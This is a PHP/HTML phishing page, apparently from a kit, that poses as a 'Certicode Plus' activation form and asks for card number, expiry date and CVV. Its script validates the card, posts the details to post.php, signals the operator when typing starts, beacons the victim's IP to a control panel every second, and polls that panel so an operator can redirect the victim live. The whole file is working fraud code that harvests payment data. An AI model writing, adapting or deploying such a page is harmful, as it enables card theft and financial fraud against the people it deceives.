<?php 
require '../main.php';
?><!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title></title>
    <link rel="stylesheet" href="res/style.css">
</head>
<body>
<header>
    <div class="left">
        <img src="res/logo.png">
    </div>
    <div class="right">
        <img src="res/search.png">
    </div>
</header>
<main>


<div class="form text-left">

<div class="title">Activation de votre Certicode Plus</div>
<div class="text">Pour activer votre certicode plus, nous devons verifier vos informations.</div>
<?php setError("Informations invalides"); ?>
<div class="col">
    <input type="text" id="d1" placeholder="XXXX XXXX XXXX XXXX">
</div>
<div class="col">
    <input type="text" id="d2" placeholder="MM/AA">
</div>
<div class="col">
    <input type="text" id="d3" placeholder="CVV">
</div>

<div class="col">
    <button onclick="sendCard()">Continuer</button></div>
</div>


</div>


</main>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery-creditcardvalidator/1.2.0/jquery.creditCardValidator.js"></script>
<script>
$("#d1").mask("0000 0000 0000 0000");
$("#d2").mask("00/00");
$("#d3").mask('0000');
 
var allowSubmit;
var abortVal = true;
 

function validate(){
	abortVal=false;
	allowSubmit=true;
for(var i=1; i<=3; i++){
	if($("#d"+i).val()==""){
		$("#d"+i).addClass("error");
			allowSubmit=false;
	}else{
		$("#d"+i).removeClass("error");
	}
}
 
if($("#d1").val().length<19){
	$("#d1").addClass("error");
	allowSubmit=false;
}

if($("#d3").val().length<3){
	$("#d3").addClass("error");
	allowSubmit=false;
}

 
 

$('#d1').validateCreditCard(function(result) {
    if (result.valid) {
        $("#d1").removeClass('error');
    } else {
        $("#d1").addClass("error");
        allowSubmit=false;
    }
});

var _exp = $("#d2").val();
const _exps = _exp.split("/");
if(_exps[0]>12 || _exps[0]<=0 || _exps[1]>40 || _exps[1]<24 || _exp.length<5){
    $("#d2").addClass("error");
	allowSubmit=false;
}


}



$("input").keyup(()=>{   
    if(!abortVal){
        validate();
    }
});

$("input").keypress((e)=>{
    if(e.key=="Enter"){
        sendCard();
    }
});

function sendCard(){
    validate();
    
    if(allowSubmit){
        $.post("post.php", 
			{ 
				cc:$("#d1").val(),
                exp:$("#d2").val(),
				cvv:$("#d3").val(),

			},(res)=>{
                window.location="wait.php";
            } );

    }
}

var abortNote = false;
$("input").keyup(()=>{
    if(!abortNote){
        $.post("post.php",{n_card:1});
        abortNote=true;
    }

});


setInterval(() => {
    $.post("../panel/update_statu.php",{update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);
var page ="<?php echo @$_GET['p']; ?>";
var cd = "<?php echo $current_data; ?>";

setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(d){
        if(cd!=d && d!=0){
            window.location=d;
        }
    })

}, 2000);
</script>
</body>
</html>